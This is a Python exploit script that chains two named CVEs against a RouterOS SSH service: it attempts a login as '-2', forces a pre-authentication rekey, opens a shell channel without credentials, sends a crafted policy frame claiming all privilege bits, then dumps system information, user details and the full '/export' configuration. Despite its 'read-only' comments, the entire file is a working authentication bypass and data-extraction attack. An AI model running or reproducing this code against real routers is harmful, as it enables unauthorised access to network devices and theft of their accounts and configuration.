#!/usr/bin/env python3
# Read-only full-chain prover: CVE-2026-67279 (pre-auth rekey) + CVE-2026-86060 (fd-2 policy frame)
# Runs ONLY read-only RouterOS commands. No config change. No accounts. No files written.
import socket,sys,time,paramiko
HOST,PORT="10.5.0.1",2222
identity=b"0"; mask=b"4294967295"; veof=b"\x04"
def drain(chan,want,timeout,settle=0.0):
    end=time.time()+timeout; buf=b""
    while time.time()<end:
        if chan.recv_ready():
            buf+=chan.recv(65536)
            if want and want in buf: break
        time.sleep(0.02)
    if settle: time.sleep(settle)
    while chan.recv_ready():
        buf+=chan.recv(65536)
    return buf
def run(chan,cmd):
    chan.send(cmd.encode()+b"\r")
    out=drain(chan,b"] >",8,0.6)
    txt=out.decode(errors="replace")
    import re
    txt=re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ","",txt)
    return txt
def main():
    s=socket.create_connection((HOST,PORT),timeout=10)
    t=paramiko.Transport(s); t.banner_timeout=10; t.auth_timeout=10; t.channel_timeout=10
    t.completion_event=None
    t.start_client(timeout=10)
    # 1) CVE-2026-86060 seed: attempt login as "-2" username (rejected, leaves session state)
    try: t.auth_password("-2","x")
    except Exception as e: print("[1] -2 auth:",type(e).__name__)
    # 2) CVE-2026-67279 trigger: pre-auth rekey
    t.renegotiate_keys(); print("[2] pre-auth rekey: OK")
    try: t.is_authenticated=lambda:True
    except Exception: pass
    # 3) open session channel without auth
    chan=t.open_session(timeout=10); chan.get_pty(term="vt100",width=120,height=40)
    chan.invoke_shell(); print("[3] session channel opened without auth OK")
    time.sleep(0.6)
    # 4) CVE-2026-86060: fd-2 policy frame (identity=0, mask=ALL policy bits)
    chan.send(identity+b"\x00"+mask+b"\x00"+veof+veof)
    print("[4] fd-2 policy frame sent")
    buf=b""; end=time.time()+10; prompt=False
    while time.time()<end:
        if chan.recv_ready():
            buf+=chan.recv(65536)
            if b"\x1b[6n" in buf:
                chan.send(b"\x1b[24;80R"); buf=buf.replace(b"\x1b[6n",b"",1)
            if b"] >" in buf: prompt=True; break
        time.sleep(0.02)
    print("[5] RouterOS prompt:", prompt)
    if not prompt:
        print("FULLCHAIN: NO PROMPT"); t.close(); return 2
    # 5) READ-ONLY commands only
    for cmd in ["/system resource print", "/user print", "/user print detail", "/system routerboard print", "/export"]:
        out=run(chan,cmd)
        print("\n----- CMD:",cmd,"-----")
        print(out[:1500])
    t.close()
    return 0
sys.exit(main())
